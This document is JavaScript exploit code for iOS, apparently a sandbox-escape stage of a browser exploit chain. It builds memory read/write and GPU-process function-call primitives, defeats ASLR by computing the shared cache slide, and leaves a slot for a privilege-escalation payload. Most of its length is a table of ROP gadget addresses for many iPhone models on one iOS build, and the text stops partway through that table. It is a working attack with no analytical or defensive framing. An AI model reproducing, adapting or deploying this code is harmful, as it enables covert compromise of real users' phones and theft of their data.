(() => {
  sbx1_begin = Date.now();
  const peCode = "&v={{LPE_64BITE}}";
  let wc_fcall = fcall;
  let wc_uread64 = read64;
  let uread64 = gpuRead64;
  let uwrite64 = gpuWrite64;
  let pacia = gpuPacia;
  let pacib = gpuPacib;
  let gpu_fcall_sleep = null && gpuFcallEnableSleep;
  let gpu_fcall_wake = null && gpuFcallDisableSleep;
  function LOG(msg) {
    if (true) print('sbx1: ' + msg);
  }
  LOG("[DIAG] sbx1_main.js IIFE entered, ts=" + Date.now());
  LOG("[DIAG] iOS version: " + (navigator.userAgent.match(/iPhone OS ([0-9_]+)/)?.[1] || "unknown"));
  let wc_get_cstring = function (js_str) {
    let s = js_str + "\x00";
    resolve_rope(s);
    return wc_uread64(wc_uread64(addrof(s) + 0x8n) + 0x8n);
  };
  let get_cstring = function (js_str) {
    let gpu_cstr = gpuCopyBuffer(wc_get_cstring(js_str), BigInt(js_str.length) + 1n);
    return gpu_cstr;
  };
  let func_resolve = function (symbol) {
    return gpuDlsym(0xFFFFFFFFFFFFFFFEn, symbol);
  };
  let GPU_CALLOC = func_resolve("calloc");
  function gpu_new_uint64_t(val = 0n) {
    let buf = gpu_fcall(GPU_CALLOC, 1n, 0x8n);
    uwrite64(buf, val);
    return buf;
  }
  function adjust_pivot_stack() {
    return;
  }
  function get_shared_cache_slide() {
    if (globalThis['sc_slide'] != undefined) {
      return sc_slide;
    }
    let start_address = gpu_new_uint64_t();
    gpu_fcall(func_resolve("syscall"), 294n, 0n, 0n, 0n, 0n, 0n, 0n, 0n, start_address);
    let DYLD_SHARED_CACHE_LOAD_ADDR = 0x0000000180000000n;
    let dyld_shared_cache_slide = uread64(start_address) - DYLD_SHARED_CACHE_LOAD_ADDR;
    return dyld_shared_cache_slide;
  }
  function uread8(where) {
    return uread_bitsize(where, 8n).asInt32s()[0];
  }
  function uwrite8(where, what) {
    return uwrite_bitsize(where, BigInt(what), 8n);
  }
  function cmp8_wait_for_change(where, what) {
    return;
    let target = BigInt(what);
    while (true) {
      let val = uread64(where) & 0xffn;
      if (val != target) {
        break;
      }
    }
  }
  function cmp8_wait_for_value(where, what) {
    let target = BigInt(what);
    let start_interval = Date.now();
    let diff = 0;
    while (true && diff < 2000) {
      let val = uread64(where) & 0xffn;
      if (val == target) {
        break;
      }
      const now = Date.now();
      diff = now - start_interval;
    }
    if(diff >= 2000)
    {
      LOG("Break on timeout");
      return false;
    }
    return true;
  }
  function xpac(ptr) {
    return ptr.noPAC();
  }
  function xpac_full(ptr) {
    if (ptr === 0n) return 0n;
    return 0xFFFFFFF000000000n | (ptr.noPAC() & 0xFFFFFFFFFn);
  }
  function xpac_kc(ptr) {
    if (ptr === 0n) return 0n;
    return ptr & 0x7FFFFFFFFFn;
  }
  LOG("[DIAG] calling get_shared_cache_slide()...");
  let shared_cache_slide = get_shared_cache_slide();
  LOG("[DIAG] shared_cache_slide=" + shared_cache_slide.hex());
  let dyld_patching_fptr_offset = 0x208n;
  let integrated = true;
  let use_js_thread = 0;
  let set_x19_gadget = 0n;
  let set_x30_gadget = 0n;
  let load_x0_0x0_gadget = 0n;
  let load_x0_0x0_gadget_data = 0n;
  let new_save_x0_gadget = 0n;
  let new_save_x0_gadget_data = 0n;
  let isNAN_lr_gadget = 0n;
  let mov_x8_x0_gadget = 0n;
  let leak_surface_address_gadget = 0n;
  let mov_x0_x8_gadget = 0n;
  let save_sp_gadget = 0n;
  let save_x0_gadget = 0n;
  let save_x0_gadget_data = 0n;
  let mov_x20_x19_gadget = 0n;
  let restore_sp_gadget = 0n;
  let xpac_gadget = 0n;
  let restore_sp_gadget_data = 0n;
  let load_x1_0x30_gadget = 0n;
  let load_x1_0x30_gadget_data = 0n;
  let load_x0_0x18_gadget = 0n;
  let load_x0_0x18_gadget_data = 0n;
  let dyld_objc_patching_gadget = 0n;
  let dyld_signPointer_gadget = 0n;
  let dyld_patching_noprolog_gadget = 0n;
  let malloc_restore_2_gadget = 0n;
  let set_sp_gadget = 0n;
  let read_surface_address_gadget = 0n;
  let malloc_restore_0_gadget = 0n;
  let malloc_restore_1_gadget = 0n;
  let malloc_restore_3_gadget = 0n;
  let dyld_patching_dispatcher_gadget = 0n;
  let braaz_x8_gadget = 0n;
  let transformSurface_gadget = 0n;
  let tcall_CRLG = 0n;
  let tcall_X0LG = 0n;
  let tcall_RLG = 0n;
  let tcall_CSSG = 0n;
  let tcall_DSSG = 0n;
  let tcall_DG = 0n;
  let _CFObjectCopyProperty = 0n;
  let load_x1x3x8 = 0n;
  let fcall_14_args_write_x8 = 0n;
  let _4_fcalls = 0n;
  let self_loop = 0n;
  let jsvm_isNAN_fcall_gadget = 0n;
  let jsvm_isNAN_fcall_gadget2 = 0n;
  let store_x0_x0 = 0n;
  let str_x1_x2 = 0n;
  let mov_x0_x22 = 0n;
  let add_x22_0x90 = 0n;
  if (integrated) {
    sbx1_offsets = {
   "iPhone11,2_4_6_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecf72ecn,
      tcall_X0LG: 0x21ed72f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260f0198cn,
      fcall_14_args_write_x8: 0x24c44cf7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a994fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone11,8_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecbf2ecn,
      tcall_X0LG: 0x21ed6ef24n,
      tcall_RLG: 0x20db2e218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260ef098cn,
      fcall_14_args_write_x8: 0x24c414f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a95cfd4n,
      transformSurface_gadget: 0x20ff14970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone12,1_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecc32ecn,
      tcall_X0LG: 0x21ed72f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260fe298cn,
      fcall_14_args_write_x8: 0x24c460f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a960fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone12,3_5_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ecc32ecn,
      tcall_X0LG: 0x21ed72f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260fe298cn,
      fcall_14_args_write_x8: 0x24c460f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a960fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone12,8_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ebdb2ecn,
      tcall_X0LG: 0x21ed6ef24n,
      tcall_RLG: 0x20db2e218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x260f2198cn,
      fcall_14_args_write_x8: 0x24c370f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a878fd4n,
      transformSurface_gadget: 0x20ff14970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone13,1_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eae52ecn,
      tcall_X0LG: 0x21ed85f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26127d98cn,
      fcall_14_args_write_x8: 0x24c633f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a782fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone13,2_3_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eae92ecn,
      tcall_X0LG: 0x21ed89f24n,
      tcall_RLG: 0x20db36218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26161e98cn,
      fcall_14_args_write_x8: 0x24c637f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a786fd4n,
      transformSurface_gadget: 0x20ff1c970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone13,4_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eae92ecn,
      tcall_X0LG: 0x21ed89f24n,
      tcall_RLG: 0x20db36218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26161e98cn,
      fcall_14_args_write_x8: 0x24c637f7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a786fd4n,
      transformSurface_gadget: 0x20ff1c970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,2_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eabd2ecn,
      tcall_X0LG: 0x21ed8df24n,
      tcall_RLG: 0x20db3a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2619ec98cn,
      fcall_14_args_write_x8: 0x24c683f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a75afd4n,
      transformSurface_gadget: 0x20ff20970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone14,3_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eabd2ecn,
      tcall_X0LG: 0x21ed8df24n,
      tcall_RLG: 0x20db3a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2619ec98cn,
      fcall_14_args_write_x8: 0x24c683f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a75afd4n,
      transformSurface_gadget: 0x20ff20970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone14,4_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eab52ecn,
      tcall_X0LG: 0x21ed85f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26164398cn,
      fcall_14_args_write_x8: 0x24c67bf7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a752fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,5_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23eab52ecn,
      tcall_X0LG: 0x21ed85f24n,
      tcall_RLG: 0x20db32218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x26164398cn,
      fcall_14_args_write_x8: 0x24c67bf7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a752fd4n,
      transformSurface_gadget: 0x20ff18970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,6_22E240": {
      malloc_restore_2_gadget: 0x1a96445d0n,
      dyld_signPointer_gadget: 0x1a963c1e0n,
      malloc_restore_0_gadget: 0x18fd9228cn,
      malloc_restore_1_gadget: 0x1ca4985c8n,
      malloc_restore_3_gadget: 0x19031ecd4n,
      self_loop: 0x1900e0d9cn,
      tcall_CRLG: 0x23ea312ecn,
      tcall_X0LG: 0x21ed89f24n,
      tcall_RLG: 0x20db36218n,
      tcall_CSSG: 0x1ad44dbbcn,
      tcall_DSSG: 0x1a9ba7c24n,
      tcall_DG: 0x1dffe5ff4n,
      _CFObjectCopyProperty: 0x18e5a54d8n,
      load_x1x3x8: 0x2615f298cn,
      fcall_14_args_write_x8: 0x24c5eff7cn,
      _4_fcalls: 0x1c620bbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8c995cn,
      jsvm_isNAN_fcall_gadget2: 0x1803ae524n,
      store_x0_x0: 0x194328068n,
      mov_x0_x22: 0x19412b870n,
      str_x1_x2: 0x1e6664b50n,
      add_x22_0x90: 0x23a6cefd4n,
      transformSurface_gadget: 0x20ff1c970n,
      xpac_gadget: 0x1b63d615cn
   },
   "iPhone14,7_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eacd2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a0398cn,
      fcall_14_args_write_x8: 0x24c693f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a76afd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone14,8_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eacd2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a0398cn,
      fcall_14_args_write_x8: 0x24c693f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a76afd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,2_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261df898cn,
      fcall_14_args_write_x8: 0x24c6d4f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,3_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb0d2ecn,
      tcall_X0LG: 0x21ed9df24n,
      tcall_RLG: 0x20db4a218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261df898cn,
      fcall_14_args_write_x8: 0x24c6d4f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aafd4n,
      transformSurface_gadget: 0x20ff30970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,4_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a9d98cn,
      fcall_14_args_write_x8: 0x24c6d8f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone15,5_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda1f24n,
      tcall_RLG: 0x20db4e218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x261a9d98cn,
      fcall_14_args_write_x8: 0x24c6d8f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff34970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone16,1_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2625fc98cn,
      fcall_14_args_write_x8: 0x24ce88f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone16,2_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
      tcall_RLG: 0x20db52218n,
      tcall_CSSG: 0x1ad451bbcn,
      tcall_DSSG: 0x1a9babc24n,
      tcall_DG: 0x1dffe9ff4n,
      _CFObjectCopyProperty: 0x18e5a94d8n,
      load_x1x3x8: 0x2625fc98cn,
      fcall_14_args_write_x8: 0x24ce88f7cn,
      _4_fcalls: 0x1c620fbf8n,
      jsvm_isNAN_fcall_gadget: 0x19e8cd95cn,
      jsvm_isNAN_fcall_gadget2: 0x1803b2524n,
      store_x0_x0: 0x19432c068n,
      mov_x0_x22: 0x19412f870n,
      str_x1_x2: 0x1e6668b50n,
      add_x22_0x90: 0x23a7aefd4n,
      transformSurface_gadget: 0x20ff38970n,
      xpac_gadget: 0x1b63da15cn
   },
   "iPhone17,1_22E240": {
      malloc_restore_2_gadget: 0x1a96485d0n,
      dyld_signPointer_gadget: 0x1a96401e0n,
      malloc_restore_0_gadget: 0x18fd9628cn,
      malloc_restore_1_gadget: 0x1ca49c5c8n,
      malloc_restore_3_gadget: 0x190322cd4n,
      self_loop: 0x1900e4d9cn,
      tcall_CRLG: 0x23eb112ecn,
      tcall_X0LG: 0x21eda5f24n,
